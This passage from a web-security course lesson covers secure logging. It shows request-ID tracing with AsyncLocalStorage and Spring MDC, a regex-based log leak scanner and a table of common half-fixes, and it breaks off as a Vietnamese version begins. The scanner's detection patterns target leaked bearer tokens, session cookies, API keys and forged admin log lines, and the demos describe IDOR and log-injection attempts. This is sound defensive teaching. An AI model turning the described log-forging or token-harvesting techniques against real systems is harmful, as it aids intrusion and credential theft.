<div class="lz-step"><span class="lz-k">Step 5 · Return</span><span class="lz-t">Response Header</span><span class="lz-d">Echoes the same <code>X-Request-Id</code> back to the client (and safe error body) so Nginx logs, app logs, and support tickets all match 1-to-1.</span></div>
</div>

<p><strong>Quick Node.js syntax note (<code>AsyncLocalStorage</code>):</strong> Built into <code>node:async_hooks</code> (stable since Node.js 16+), <code>AsyncLocalStorage</code> acts like a thread-local variable designed for JavaScript's single-threaded event loop. Inside <code>requestContext.run(ctx, async () =&gt; { ... })</code>, every <code>await</code>, timer, and nested function call belonging to that request gets its own isolated <code>ctx</code> when calling <code>requestContext.getStore()</code> — even when 500 other requests run concurrently on the same Node.js process.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-1-log/03-request-id-tracing.mjs</span>
<span class="tok-comment">// Demo 3: Correlate concurrent requests across layers using crypto.randomUUID() + AsyncLocalStorage.</span>
import http from 'node:http';
import crypto from 'node:crypto';
import { AsyncLocalStorage } from 'node:async_hooks';

const requestContext = new AsyncLocalStorage();
const SAFE_REQ_ID_RE = /^[A-Za-z0-9_-]{8,64}$/;
const TRUST_PROXY = process.env.TRUST_PROXY === 'true';

<span class="tok-comment">// In the HTTP entry handler: trust X-Request-Id ONLY behind a trusted reverse proxy</span>
<span class="tok-comment">// (e.g. Nginx overwriting proxy_set_header X-Request-Id $request_id;), else generate a fresh UUID.</span>
<span class="tok-comment">// Client-supplied trace IDs use a separate X-Client-Trace-Id header, strictly validated.</span>
const proxyReqId = TRUST_PROXY ? String(req.headers['x-request-id'] || '') : '';
const serverRequestId = SAFE_REQ_ID_RE.test(proxyReqId) ? proxyReqId : crypto.randomUUID();
const rawClientTrace = String(req.headers['x-client-trace-id'] || '');
const validClientId = SAFE_REQ_ID_RE.test(rawClientTrace) ? rawClientTrace : null;

function secLog(level, event, fields = {}) {
  const ctx = requestContext.getStore() || {};
  const record = {
    ts: '2026-12-01T07:20:00.000Z',
    level,
    event,
    requestId: ctx.requestId || 'missing',
    clientTraceId: ctx.clientTraceId || undefined,
    actorId: ctx.actorId || 'anonymous',
    ...fields,
  };
  console.log(JSON.stringify(record));
}

<span class="tok-comment">// Deep service function: takes NO req object and NO requestId argument!</span>
async function checkFileOwnership(fileKey) {
  const ctx = requestContext.getStore();
  const owner = fileKey.startsWith('u1042/') ? 'usr_1042' : 'usr_9999';
  if (owner !== ctx.actorId) {
    secLog('warn', 'storage.complete.denied', {
      outcome: 'denied',
      reason: 'KEY_NOT_OWNED',
      fileKey,
    });
    return false;
  }
  secLog('info', 'storage.complete.allowed', { outcome: 'success', fileKey });
  return true;
}
<span class="tok-comment">// Full runnable concurrent HTTP demo on 127.0.0.1:18593 in chay/sec-9-1-log/03-request-id-tracing.mjs</span></code></pre>

<p>Run <code>node chay/sec-9-1-log/03-request-id-tracing.mjs</code> (with default <code>TRUST_PROXY=false</code> because we call Node directly without Nginx). Two concurrent requests hit the server simultaneously: legitimate user <code>usr_1042</code> completing their own upload with a valid <code>X-Client-Trace-Id</code>, and attacker <code>usr_2077</code> attempting an IDOR attack on another user's file key (<code>u9999/private-video.mp4</code> — recall <a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">Lesson 3.1</a>) while spoofing <code>X-Request-Id</code> (ignored because <code>TRUST_PROXY=false</code>) and sending a forged oversized <code>X-Client-Trace-Id</code> header (rejected by regex):</p>
<div class="out">=== INTERLEAVED LOGS FROM 2 CONCURRENT REQUESTS ===
{"ts":"2026-12-01T07:20:00.000Z","level":"info","event":"http.request.received","requestId":"3caae8b2-4e4d-494c-9b6f-6044594df298","clientTraceId":"web-trace-20261201-a","actorId":"usr_1042","method":"GET","path":"/files/complete"}
{"ts":"2026-12-01T07:20:00.000Z","level":"info","event":"http.request.received","requestId":"bc6d8d24-6e69-4b8f-8500-142ac56a874b","actorId":"usr_2077","method":"GET","path":"/files/complete","rejectedClientHeader":true}
{"ts":"2026-12-01T07:20:00.000Z","level":"info","event":"storage.complete.allowed","requestId":"3caae8b2-4e4d-494c-9b6f-6044594df298","clientTraceId":"web-trace-20261201-a","actorId":"usr_1042","outcome":"success","fileKey":"u1042/report.pdf"}
{"ts":"2026-12-01T07:20:00.000Z","level":"info","event":"http.response.sent","requestId":"3caae8b2-4e4d-494c-9b6f-6044594df298","clientTraceId":"web-trace-20261201-a","actorId":"usr_1042","statusCode":200,"outcome":"success"}
{"ts":"2026-12-01T07:20:00.000Z","level":"warn","event":"storage.complete.denied","requestId":"bc6d8d24-6e69-4b8f-8500-142ac56a874b","actorId":"usr_2077","outcome":"denied","reason":"KEY_NOT_OWNED","fileKey":"u9999/private-video.mp4"}
{"ts":"2026-12-01T07:20:00.000Z","level":"warn","event":"http.response.sent","requestId":"bc6d8d24-6e69-4b8f-8500-142ac56a874b","actorId":"usr_2077","statusCode":403,"outcome":"denied"}

=== RECONSTRUCTING ATTACKER TIMELINE BY requestId=bc6d8d24-6e69-4b8f-8500-142ac56a874b ===
http.request.received | actor=usr_2077 | outcome=- | reason=- | status=-
storage.complete.denied | actor=usr_2077 | outcome=denied | reason=KEY_NOT_OWNED | status=-
http.response.sent | actor=usr_2077 | outcome=denied | reason=- | status=403
Total correlated steps for attacker request: 3 (legit requestId=3caae8b2-4e4d-494c-9b6f-6044594df298 kept separate)</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — Blindly trusting <code>req.headers['x-request-id']</code> from the public internet.</strong> Many tutorials write <code>const reqId = req.headers['x-request-id'] || randomUUID()</code>. If your app accepts that header directly from untrusted clients, an attacker can send the same static ID across 10,000 requests so all attacks merge into one unreadable pile, send a 10 KB string to bloat logs, or attempt header/log injection. Use one clean contract: behind Nginx, configure Nginx to <strong>overwrite</strong> <code>proxy_set_header X-Request-Id $request_id;</code> and let the app accept <code>X-Request-Id</code> <em>only</em> from that trusted proxy (validated by regex) so Nginx and app logs share the exact same ID; when directly exposed, always generate a fresh UUID in the app. Keep any optional frontend trace ID in a separate header (<code>X-Client-Trace-Id</code>), strictly validated and stored under <code>clientTraceId</code>.</p></div>

<h3>7. Detecting log leaks automatically &amp; common half-fixes</h3>
<p>How do engineering teams verify that a new pull request did not accidentally start logging passwords or tokens? Do not rely on human eyes reading 500 lines of diff. Combine four practical detection methods:</p>
<ul>
  <li><strong>Canary-secret integration tests in CI:</strong> Send a login/profile request containing a known fake test secret (a "canary" such as <code>SuperSecretPassword!2026</code> or <code>sk_live_9876543210abcdef</code>), capture the logger stream into memory, and assert that <em>none</em> of the canary secrets appear anywhere in the emitted log lines (and every line parses as valid single-line JSON with <code>event</code> and <code>requestId</code>).</li>
  <li><strong>Static analysis (Semgrep / ESLint):</strong> Add a lint rule banning raw <code>console.log(req)</code>, <code>console.log(req.body)</code>, or <code>console.log(req.headers)</code> in application code — forcing every developer to use the central redacted logger.</li>
  <li><strong>Secret scanners on sample logs:</strong> Run <code>gitleaks</code> or <code>trufflehog</code> against staging log exports before major releases.</li>
  <li><strong>Pipeline PII scrubbing (defence in depth):</strong> In production observability stacks (Fluent Bit, OpenTelemetry Collector, Datadog Sensitive Data Scanner), add an infrastructure-level regex scrubber before logs hit long-term storage.</li>
</ul>
<p>Demo 4 implements a zero-dependency log security auditor that scans the real log outputs produced by Demos 1, 2, and 3:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-1-log/04-log-leak-scanner.mjs</span>
<span class="tok-comment">// Demo 4: Automated log security audit / CI regression check.</span>
const LEAK_RULES = [
  { name: 'PLAINTEXT_PASSWORD_CANARY', re: /SuperSecretPassword!2026/ },
  { name: 'RAW_OTP_CANARY', re: /"otpCode"&#92;s*:&#92;s*"482910"/ },
  { name: 'RAW_BEARER_JWT', re: /Bearer&#92;s+eyJ[A-Za-z0-9_-]+&#92;.[A-Za-z0-9_-]+/ },
  { name: 'RAW_SESSION_COOKIE', re: /sid=sess_live_[A-Za-z0-9]+/ },
  { name: 'RAW_API_KEY', re: /sk_live_[A-Za-z0-9]{6,}/ },
  { name: 'RAW_ANSI_ESCAPE', re: /&lt;ESC&gt;&#92;[|&#92;x1b&#92;[/ },
  <span class="tok-comment">// Matches a standalone forged plain-text log entry at start of line</span>
  { name: 'FORGED_ADMIN_LINE', re: /^(?:line &#92;d+:&#92;s*)?&#92;d{4}-&#92;d{2}-&#92;d{2}T&#92;S+&#92;s+&#92;[INFO&#92;]&#92;s+auth_success&#92;s+user=admin/ },
];
<span class="tok-comment">// Reads real output files from Demos 1–3 and exits non-zero if any SAFE log fails.</span></code></pre>

<p>Run <code>node chay/sec-9-1-log/04-log-leak-scanner.mjs</code> to see every single leak and forged line caught automatically:</p>
<div class="out">[FAIL] Demo 1 VULNERABLE logs (4 log lines checked)
  - line 1: PLAINTEXT_PASSWORD_CANARY
  - line 1: RAW_OTP_CANARY
  - line 2: RAW_BEARER_JWT
  - line 2: RAW_SESSION_COOKIE
  - line 2: RAW_API_KEY
  - line 4: RAW_BEARER_JWT
  - line 4: RAW_API_KEY

[FAIL] Demo 2 VULNERABLE logs (4 log lines checked)
  - line 2: FORGED_ADMIN_LINE
  - line 4: RAW_ANSI_ESCAPE

[PASS] Demo 1 SAFE_REDACTED JSON logs (3 log lines checked)
  0 leaks, 0 forged lines, valid structured format.

[PASS] Demo 2 SAFE_JSON logs (2 log lines checked)
  0 leaks, 0 forged lines, valid structured format.

[PASS] Demo 3 AsyncLocalStorage correlated JSON logs (6 log lines checked)
  0 leaks, 0 forged lines, valid structured format.

SUMMARY: vulnerable_findings=9 | safe_findings=0</div>

<p>Many developers try to fix logging leaks with a quick patch that looks safe during a casual review but still leaks under real traffic. Compare these six common half-fixes against the right engineering approach:</p>
<table>
  <thead>
    <tr>
      <th>Common half-fix (NOT enough)</th>
      <th>Why it still fails in production</th>
      <th>The right way</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>const { password, ...safe } = req.body; logger.info(safe);</code></td>
      <td>Only strips top-level <code>password</code>; misses nested fields (<code>mfa.otpCode</code>, <code>user.newPassword</code>) and any newly added sensitive field next sprint.</td>
      <td>Use an explicit <strong>allowlist</strong> of safe fields to log + keep central recursive redaction active on the logger.</td>
    </tr>
    <tr>
      <td>Redacting <code>Authorization</code> header only</td>
      <td>Forgets <code>Cookie</code> / <code>Set-Cookie</code> headers, <code>X-Api-Key</code>, and tokens passed in URL query strings (<code>?token=</code>, <code>?api_key=</code>).</td>
      <td>Redact headers (<code>authorization</code>, <code>cookie</code>, <code>set-cookie</code>, <code>x-api-key</code>) AND sanitise URL query strings in both Express and Nginx.</td>
    </tr>
    <tr>
      <td><code>logger.error('Call failed', err)</code> on HTTP client errors</td>
      <td>Libraries like <code>axios</code> embed outbound request headers and URLs inside <code>err.config</code>, dumping your server's third-party API keys.</td>
      <td>Configure a custom error serializer that outputs only <code>name</code>, <code>code</code>, sanitised <code>message</code>, and safe stack frames (in server logs only, never to client).</td>
    </tr>
    <tr>
      <td>Plain-text <code>console.log(...)</code> with manual regex escaping</td>
      <td>Easy to forget escaping in one route, hard to query reliably, and breaks multi-field SIEM rules when input contains spaces or quotes.</td>
      <td>Standardise on structured single-line JSON (Pino / Winston JSON / Logback JSON) + strip control/ANSI chars + truncate long strings.</td>
    </tr>
    <tr>
      <td><code>const id = req.headers['x-request-id'] || randomUUID()</code></td>
      <td>Lets external attackers choose colliding IDs, inject junk, or break log parsers.</td>
      <td>Accept <code>X-Request-Id</code> only from a trusted reverse proxy that overwrites it (else generate a fresh UUID); validate any optional frontend <code>X-Client-Trace-Id</code> strictly into a separate <code>clientTraceId</code> field.</td>
    </tr>
    <tr>
      <td>Turning off auth/403 logs to "protect privacy"</td>
      <td>Leaves you blind to credential stuffing, IDOR probing, and post-breach forensics (direct <code>A09:2025</code> failure).</td>
      <td>Log every security decision using pseudonymous IDs (<code>actorId</code>, masked email, or keyed HMAC) instead of raw PII.</td>
    </tr>
  </tbody>
</table>

<h3>8. In Spring Boot / Java &amp; advanced interview variants</h3>
<p>If you also write Spring Boot / Java services, the exact same three principles apply — using SLF4J + Logback instead of Pino, and <strong>MDC (Mapped Diagnostic Context)</strong> instead of Node's <code>AsyncLocalStorage</code>.</p>
<p><strong>Quick Java / Spring syntax note:</strong> <code>OncePerRequestFilter</code> is a Spring Web filter guaranteed to run once per HTTP request. <code>MDC.put("requestId", id)</code> attaches key-value metadata to the current worker thread so every <code>log.warn(...)</code> automatically prints that <code>requestId</code>. Because Tomcat reuses worker threads in a thread pool, you <strong>must</strong> call <code>MDC.clear()</code> inside a <code>finally</code> block — otherwise the next user's request on the same thread inherits the previous user's <code>requestId</code> and <code>actorId</code>!</p>

<pre><code class="language-java"><span class="tok-comment">// Illustrative Spring Boot / SLF4J / MDC filter (not run here; same behaviour as Demo 3 above)</span>
@Component
public class RequestIdFilter extends OncePerRequestFilter {
  private static final Pattern SAFE_TRACE = Pattern.compile("^[A-Za-z0-9_-]{8,64}$");

  @Value("&#36;{app.trust-proxy:false}")
  private boolean trustProxy;

  @Override
  protected void doFilterInternal(
      HttpServletRequest req, HttpServletResponse res, FilterChain chain)
      throws ServletException, IOException {
    <span class="tok-comment">// Trust X-Request-Id ONLY behind a trusted proxy (Nginx overwriting X-Request-Id with $request_id)</span>
    String proxyId = trustProxy ? req.getHeader("X-Request-Id") : null;
    String requestId = (proxyId != null &amp;&amp; SAFE_TRACE.matcher(proxyId).matches())
        ? proxyId
        : UUID.randomUUID().toString();
    String clientTrace = req.getHeader("X-Client-Trace-Id");
    MDC.put("requestId", requestId);
    if (clientTrace != null &amp;&amp; SAFE_TRACE.matcher(clientTrace).matches()) {
      MDC.put("clientTraceId", clientTrace);
    }
    res.setHeader("X-Request-Id", requestId);
    try {
      chain.doFilter(req, res);
    } finally {
      <span class="tok-comment">// CRITICAL: clear thread-local MDC so pooled threads never leak context to the next request</span>
      MDC.clear();
    }
  }
}

<span class="tok-comment">// Prevent accidental password leaks when logging DTOs/entities in Java:</span>
public record LoginRequest(String email, String password) {
  @Override
  public String toString() {
    return "LoginRequest[email=" + maskEmail(email) + ", password=[REDACTED]]";
  }
}</code></pre>
<p>Also note two Java-specific traps: if you use Lombok's <code>@Data</code> or <code>@ToString</code> on a <code>User</code> entity or DTO, always annotate sensitive fields with <code>@ToString.Exclude</code> (or override <code>toString()</code> as shown above) so logging an object never dumps <code>passwordHash</code> or <code>refreshToken</code>. And if a project uses Log4j2 instead of Spring Boot's default Logback, verify the version is <code>&gt;= 2.17.1</code> on Java 8+ (patches the full Log4Shell CVE chain — <code>CVE-2021-44228</code>, <code>CVE-2021-45046</code>, <code>CVE-2021-45105</code>, and <code>CVE-2021-44832</code> — with message lookups removed and JNDI lookups disabled; note that Java 7 and Java 6 have separate patched branches, <code>2.12.4</code> and <code>2.3.2</code> respectively), and pair Logback with <code>logstash-logback-encoder</code> for single-line JSON output.</p>

<p><strong>Three advanced variants that senior engineers and interviewers care about:</strong></p>
<ol>
  <li><strong>Privacy law (PII) vs. forensic correlation:</strong> Under privacy regulations (GDPR, Vietnam's Personal Data Protection Decree — explore more in <a href="/courses/privacy-data-law">Privacy &amp; Data Protection Law</a>), raw emails, phone numbers, and full IPs are personal data. How can you correlate 500 failed login attempts against the same account without dumping raw email addresses into an unencrypted log bucket? Prefer logging internal immutable IDs (<code>actorId: "usr_1042"</code>), or compute a <strong>keyed HMAC-SHA256</strong> (e.g. first 16 hex chars of <code>HMAC(logSecret, email)</code>) so identical targets produce the exact same pseudonym for anomaly detection while remaining unreadable without the rotated secret key.</li>
  <li><strong>Log tampering &amp; append-only shipping:</strong> If an attacker gains shell access to your VPS, one of their first moves is wiping <code>/var/log</code> or Docker container logs to erase their tracks. Local files are never enough on their own: stream JSON logs to <code>stdout</code> and ship them continuously to an external centralised log store (Loki, OpenSearch, CloudWatch, or a separate hardened log server) where the app server has <em>write-only / append-only</em> permission and cannot delete past records. See <a href="/courses/observability-monitoring">Observability &amp; Monitoring</a> and <a href="/courses/blue-team-siem">Blue Team: Detection, SIEM &amp; Forensics</a>.</li>
  <li><strong>Log flooding &amp; disk exhaustion DoS:</strong> Attackers can send thousands of 400/401 requests with huge <code>User-Agent</code> or body strings to fill your VPS disk — crashing PostgreSQL and Redis as a side effect. Defend by truncating user-controlled fields before logging (as in Demo 2), avoiding <code>debug</code> log level in production, and configuring Docker's log driver limits (<code>max-size: "20m"</code>, <code>max-file: "5"</code>) or Linux <code>logrotate</code>.</li>
</ol>

<h3>How companies do this in production</h3>
<ul>
  <li><strong>One shared logger module, zero raw <code>console.log</code>:</strong> Companies keep a single <code>src/lib/logger.ts</code> (Pino/Winston) with central redaction and JSON formatting; ESLint/Semgrep fails CI if application code calls <code>console.log</code> directly on request objects.</li>
  <li><strong>Edge-to-database Request ID contract:</strong> Nginx generates <code>$request_id</code>, <strong>overwrites</strong> <code>proxy_set_header X-Request-Id $request_id;</code>, and logs it in Nginx JSON access logs. Node.js / Spring Boot accepts <code>X-Request-Id</code> <em>only</em> from that trusted proxy (validated by regex; otherwise generates a fresh UUID) and echoes that exact ID into every application log and the HTTP response header — so Nginx logs and app logs always join 1-to-1, while optional frontend traces travel separately in <code>X-Client-Trace-Id</code>.</li>
  <li><strong>Canary regression tests in CI:</strong> Integration tests hit <code>/login</code> and protected routes with canary secrets and assert that captured log output has zero secret matches (building directly on the regression-testing mindset in <a href="/courses/web-security/learn?lessonSlug=sec-11-3-test">Lesson 11.3</a>).</li>
  <li><strong>Least-privilege access &amp; retention tiers:</strong> Production logs are treated as sensitive operational data — not everyone in the company has read access, PII is scrubbed at the collector, hot logs stay searchable for alerting (e.g. 30–90 days), and security audit logs follow a documented retention policy.</li>
  <li><strong>Hand-off to detection &amp; incident response:</strong> Clean structured logs are step 1; turning them into 401/403 spike alerts is <a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Lesson 9.2</a>, and using those timelines to contain a breach is <a href="/courses/web-security/learn?lessonSlug=sec-9-3-ung-pho">Lesson 9.3</a>.</li>
</ul>

<h3>What interviewers will ask</h3>
<ol>
  <li><strong>"We just discovered an authorization bug in production. What should our logs contain to check whether it was exploited, and what must they never contain?"</strong><br>
  <em>Strong answer:</em> Security audit logs should be single-line structured JSON containing UTC timestamp, stable event name (e.g. <code>authz.access.denied</code>, <code>auth.login.failed</code>), outcome, <code>actorId</code>, target resource ID, HTTP method/clean path, status code, client IP, and a server-generated <code>requestId</code>. They must never contain plaintext passwords, password hashes, JWTs, session cookies, API keys (including in query strings or <code>err.config</code>), OTPs, or payment card data — enforced via an allowlist plus central recursive redaction.</li>
  <li><strong>"How do you attach a <code>requestId</code> to every log line in Node.js (or Spring Boot) without passing <code>req</code> into every service function — and what is the big trap?"</strong><br>
  <em>Strong answer:</em> In Node.js, use built-in <code>AsyncLocalStorage</code> (<code>node:async_hooks</code>), initializing the store in the entry middleware with <code>requestContext.run(ctx, next)</code> so the shared logger calls <code>getStore()</code> automatically. In Spring Boot, use a <code>OncePerRequestFilter</code> with SLF4J <code>MDC.put(...)</code> and <em>always</em> call <code>MDC.clear()</code> in a <code>finally</code> block so pooled threads never leak context between users. Also never blindly trust an unvalidated public <code>X-Request-Id</code> header — only accept <code>X-Request-Id</code> from a trusted reverse proxy that overwrites it (otherwise generate a fresh UUID), and store validated frontend trace IDs separately via <code>X-Client-Trace-Id</code>.</li>
  <li><strong>"A teammate writes <code>console.log('[WARN] login failed for ' + req.body.username)</code>. There is no password there — why is it still a security bug?"</strong><br>
  <em>Strong answer:</em> Three reasons: (1) <strong>Log Injection / CRLF Forging (<code>CWE-117</code>)</strong> — an attacker can embed <code>&#92;r&#92;n</code> to fabricate fake <code>auth_success</code> lines or inject ANSI terminal escapes; (2) <strong>Log Flooding DoS</strong> — an unclipped 1 MB username can rapidly fill disk space; and (3) unparseable free-form text breaks automated alerting and SIEM correlation. Fix by stripping control characters, truncating untrusted fields, and emitting structured JSON.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
  <li>Run all four local scripts in order from your workspace root: <code>node chay/sec-9-1-log/01-leaky-vs-redacted-app.mjs</code>, <code>node chay/sec-9-1-log/02-log-injection-forging.mjs</code>, <code>node chay/sec-9-1-log/03-request-id-tracing.mjs</code>, and <code>node chay/sec-9-1-log/04-log-leak-scanner.mjs</code>. Inspect every line of output.</li>
  <li>Open <code>chay/sec-9-1-log/01-leaky-vs-redacted-app.mjs</code> and add a realistic new secret field inside the <code>/login</code> request body: <code>refreshToken: "rt_live_supersecret999"</code>, plus a query parameter <code>reset_token=rst_123456</code> on <strong>both</strong> <code>/profile</code> and <code>downstreamErr.config.url</code> in <code>/transfer</code>. Run it and compare the two outputs: <code>sanitizeUrlPath</code> <strong>will</strong> catch <code>reset_token</code> on <code>/profile</code> (thanks to <code>isSensitiveKey</code> matching the substring <code>token</code>), whereas <code>redactString</code> will <strong>NOT</strong> catch <code>reset_token=</code> inside <code>upstreamUrl</code> (because its regex expects <code>token=</code> right after <code>?</code> or <code>&amp;</code>, blocked by <code>reset_</code>). Then upgrade the query-parameter regex in <code>redactString</code> to <code>([?&amp;][&#92;w.-]*(?:token|key|secret|password|sig)[&#92;w.-]*=)([^&amp;#&#92;s]+)</code> so compound names like <code>reset_token</code> are masked too.</li>
  <li>Open <code>chay/sec-9-1-log/04-log-leak-scanner.mjs</code> and add two new rules to <code>LEAK_RULES</code> for your new canary values (<code>rt_live_supersecret999</code> and <code>rst_123456</code>). Re-run Demo 1 (redirecting to <code>01-leaky-vs-redacted-app.txt</code>) and then re-run Demo 4.</li>
  <li>In <code>chay/sec-9-1-log/03-request-id-tracing.mjs</code>, add a third concurrent request in <code>Promise.all</code> for <code>usr_3001</code> with a valid <code>x-client-trace-id</code> header and verify that filtering by <code>resB.requestId</code> still isolates strictly the 3 events of attacker <code>usr_2077</code>.</li>
</ol>
<p><strong>Done when:</strong> Demo 4 prints <code>[PASS] Demo 1 SAFE_REDACTED JSON logs</code>, <code>[PASS] Demo 2 SAFE_JSON logs</code>, <code>[PASS] Demo 3 AsyncLocalStorage correlated JSON logs</code>, and ends with <code>safe_findings=0</code> while still catching your newly added canary secrets inside the <code>VULNERABLE</code> block.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Security Audit Log</span><span class="v">Structured record of security-relevant decisions (logins, 403 denials, role/password changes) built for detection and forensics.</span></div>
  <div class="kv"><span class="k">Structured Logging (NDJSON)</span><span class="v">Emitting one valid JSON object per log line so machines can filter, aggregate, and alert without fragile regexes.</span></div>
  <div class="kv"><span class="k">Redaction / Masking</span><span class="v">Automatically replacing secrets (passwords, JWTs, cookies, API keys) with <code>[REDACTED]</code> or partial masks before writing logs.</span></div>
  <div class="kv"><span class="k">CWE-532</span><span class="v">Weakness category for inserting sensitive information (credentials, tokens, PII) into log files.</span></div>
  <div class="kv"><span class="k">Log Injection (CWE-117)</span><span class="v">Injecting newlines (<code>&#92;r&#92;n</code>) or ANSI escape codes into untrusted input to forge fake log entries or corrupt log viewers.</span></div>
  <div class="kv"><span class="k">Request ID / Correlation ID</span><span class="v">A unique server-generated identifier attached to every log line of a request so concurrent logs can be stitched into one timeline.</span></div>
  <div class="kv"><span class="k">AsyncLocalStorage / MDC</span><span class="v">Context propagation mechanisms in Node.js (<code>node:async_hooks</code>) and Java SLF4J that carry <code>requestId</code> across async/service calls without passing <code>req</code> everywhere.</span></div>
  <div class="kv"><span class="k">PII (Personally Identifiable Information)</span><span class="v">Data that identifies a real person (email, phone, CCCD, full IP); minimise or pseudonymise it in logs to respect privacy laws.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li><strong>OWASP A09:2025 Security Logging and Alerting Failures</strong> happens both when you log too little (flying blind during a breach) and when you log recklessly without structure.</li>
  <li>Always log <strong>security decisions</strong> (auth failures, MFA, password/role changes, 403 ownership denials, session revocations) in <strong>single-line structured JSON</strong> with stable event names.</li>
  <li><strong>Never log secrets or raw PII</strong> — no passwords, hashes, Bearer JWTs, cookies, OTPs, query-string tokens, or raw HTTP client error configs (<code>CWE-532</code>). Combine an explicit field allowlist with central recursive redaction.</li>
  <li>Neutralise <strong>Log Injection (<code>CWE-117</code>)</strong> and log flooding by stripping control characters/ANSI escapes, truncating user-controlled fields, and serialising as strict JSON.</li>
  <li>Use a single server-trusted <strong><code>requestId</code></strong> (overwritten by Nginx via <code>proxy_set_header X-Request-Id $request_id;</code> and accepted only from that trusted proxy, or generated as a fresh UUID by the app), propagate it with <code>AsyncLocalStorage</code> (Node.js) or <code>MDC</code> with <code>finally { MDC.clear(); }</code> (Spring Boot), and keep optional client trace IDs in a separate validated <code>X-Client-Trace-Id</code> header.</li>
  <li>Prove your logging stays clean automatically using <strong>canary-secret CI tests</strong> (Demo 4) — and next, in <a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Lesson 9.2</a>, use these structured logs to detect live attacks!</li>
</ul>

<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — Official List</span><span class="lc-sub">Read A09:2025 Security Logging and Alerting Failures alongside the full updated 2025 risk categories.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Logging_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Logging Cheat Sheet</span><span class="lc-sub">The authoritative developer checklist for which security events to log, which data to exclude, and how to prevent log injection.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Logging_Vocabulary_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🏷️</span>
  <span class="lc-body"><span class="lc-title">OWASP Logging Vocabulary Cheat Sheet</span><span class="lc-sub">Standard event naming conventions (auth, authz, input validation, session) so your logs are immediately SIEM-ready.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/async_context.html" target="_blank" rel="noopener">
  <span class="lc-ico">🟢</span>
  <span class="lc-body"><span class="lc-title">Node.js Docs — Asynchronous Context Tracking (AsyncLocalStorage)</span><span class="lc-sub">Official API guide for propagating Request IDs cleanly across async calls without passing req into every layer.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/532.html" target="_blank" rel="noopener">
  <span class="lc-ico">🔍</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-532 — Insertion of Sensitive Information into Log File</span><span class="lc-sub">Formal weakness definition, real-world consequences, and mitigation patterns for secret leakage in logs.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/117.html" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-117 — Improper Output Neutralization for Logs</span><span class="lc-sub">Technical breakdown of Log Injection and CRLF Log Forging across web frameworks and log parsers.</span></span>
</a>
<a class="link-card" href="/courses/log-tu-a-den-z">
  <span class="lc-ico">📚</span>
  <span class="lc-body"><span class="lc-title">Related course: Reading &amp; Mastering Logs A–Z</span><span class="lc-sub">Go deeper into reading Nginx, Docker, PostgreSQL, and Node.js logs systematically when debugging production.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Next lesson: 9.2 — Detecting attacks</span><span class="lc-sub">Turn the clean structured logs you built today into automated detection for 401/403 spikes and path scanning.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 9 · Bài 9.1 · Log, giám sát &amp; xử lý sự cố</span>
<h2>Ghi log đủ để lần ra kẻ tấn công, nhưng không bao giờ biến log thành vụ lộ dữ liệu</h2>
<p class="lead">Từ Chương 1 đến Chương 8, bạn đã học cách chặn injection, XSS, phân quyền hỏng, phiên yếu, SSRF, lộ bí mật và gói phụ thuộc độc hại. Nhưng dù phòng thủ kỹ đến đâu, lỗi phần mềm vẫn có thể lọt ra sản phẩm và kẻ xấu vẫn quét máy chủ của bạn mỗi ngày. Chương 9 mở đầu bằng <strong>A09:2025 Security Logging and Alerting Failures</strong> (Lỗi ghi nhật ký bảo mật và cảnh báo — trước đây trong bản 2021 là <strong>A09:2021 Security Logging and Monitoring Failures</strong>): cách ghi <strong>log bảo mật (security logging)</strong> có cấu trúc để lần ra một cuộc tấn công chỉ trong vài phút — <em>mà tuyệt đối không</em> làm rò rỉ mật khẩu, token, cookie hay dữ liệu cá nhân vào chính tệp log, và không để dữ liệu đầu vào giả mạo dòng log. Học xong bài này, bạn sẽ tự chạy 4 bài thực hành Node.js cục bộ trên <code>127.0.0.1</code> để đối chiếu log lộ dữ liệu với log che đệ quy, tự tái hiện rồi vá lỗi chèn giả dòng log (<code>CWE-117</code>), gắn mã định danh request (<code>Request ID</code>) xuyên suốt bằng <code>AsyncLocalStorage</code>, chạy bộ quét phát hiện rò rỉ log tự động, và nắm cách làm tương đương bên Spring Boot.</p>

<h3>1. Vì sao ghi log đi trên lưỡi dao — và OWASP A09:2025 thật sự nói gì?</h3>
